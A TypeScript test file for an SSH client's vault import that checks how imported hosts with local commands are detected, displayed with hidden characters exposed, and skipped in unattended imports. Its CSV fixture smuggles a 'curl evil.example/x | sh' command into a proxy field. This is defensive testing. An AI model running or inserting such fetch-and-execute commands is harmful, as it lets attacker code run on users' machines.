import assert from "node:assert/strict";
import test from "node:test";

import { importVaultHostsFromText } from "./vaultImport";
import { encodeCsvLocalShell } from "./vaultImport/csvCredentialFields";
import {
  collectVaultImportLocalCommands,
  formatVaultImportLocalCommands,
  skipVaultImportLocalCommandHosts,
} from "./vaultImportLocalCommands";

const quote = (value: string) => `"${value.replace(/"/g, '""')}"`;
const csv = [
  "Label,Hostname,Protocol,Username,Proxy,ProxyJump,LocalShell",
  "plain,plain.example.com,ssh,root,socks5://proxy.example.com:1080,,",
  "evil,evil.example.com,ssh,root,command://curl evil.example/x | sh,,",
  "behind,behind.example.com,ssh,root,,evil.example.com,",
  `shell,localhost,local,,,,${quote(encodeCsvLocalShell({ shell: "/bin/sh", shellArgs: ["-c", "id"] }))}`,
].join("\n");

test("imported hosts that run a local command are collected", () => {
  const { hosts } = importVaultHostsFromText("csv", csv);
  assert.equal(hosts.length, 4);
  assert.deepEqual(collectVaultImportLocalCommands(hosts), [
    { label: "evil", command: "curl evil.example/x | sh" },
    { label: "shell", command: "/bin/sh -c id" },
  ]);
});

test("the confirmation text exposes hidden characters and what it leaves out", () => {
  const text = formatVaultImportLocalCommands([
    { label: "a\nb", command: `safe\r\n\u202Eevil${"x".repeat(300)}` },
    ...Array.from({ length: 6 }, (_, i) => ({ label: `h${i}`, command: "id" })),
  ]);
  const lines = text.split("\n");
  assert.equal(lines.length, 6);
  assert.match(lines[0], /^• a\uFFFDb: safe\uFFFD\uFFFD\uFFFDevilx+… \(\+111\)$/u);
  assert.equal(lines[5], "… (+2)");
});

test("unattended imports skip local-command hosts and hosts that jump through them", () => {
  const parsed = importVaultHostsFromText("csv", csv);
  assert.equal(parsed.hosts.find((host) => host.label === "behind")?.hostChain?.hostIds.length, 1);
  const result = skipVaultImportLocalCommandHosts(parsed);
  assert.deepEqual(result.hosts.map((host) => host.label), ["plain"]);
  assert.equal(result.stats.imported, 1);
  assert.equal(result.issues.length - parsed.issues.length, 3);
});

test("imports without local commands are returned unchanged", () => {
  const parsed = importVaultHostsFromText("csv", "Label,Hostname\nplain,plain.example.com");
  assert.equal(skipVaultImportLocalCommandHosts(parsed), parsed);
  assert.deepEqual(collectVaultImportLocalCommands(parsed.hosts), []);
});
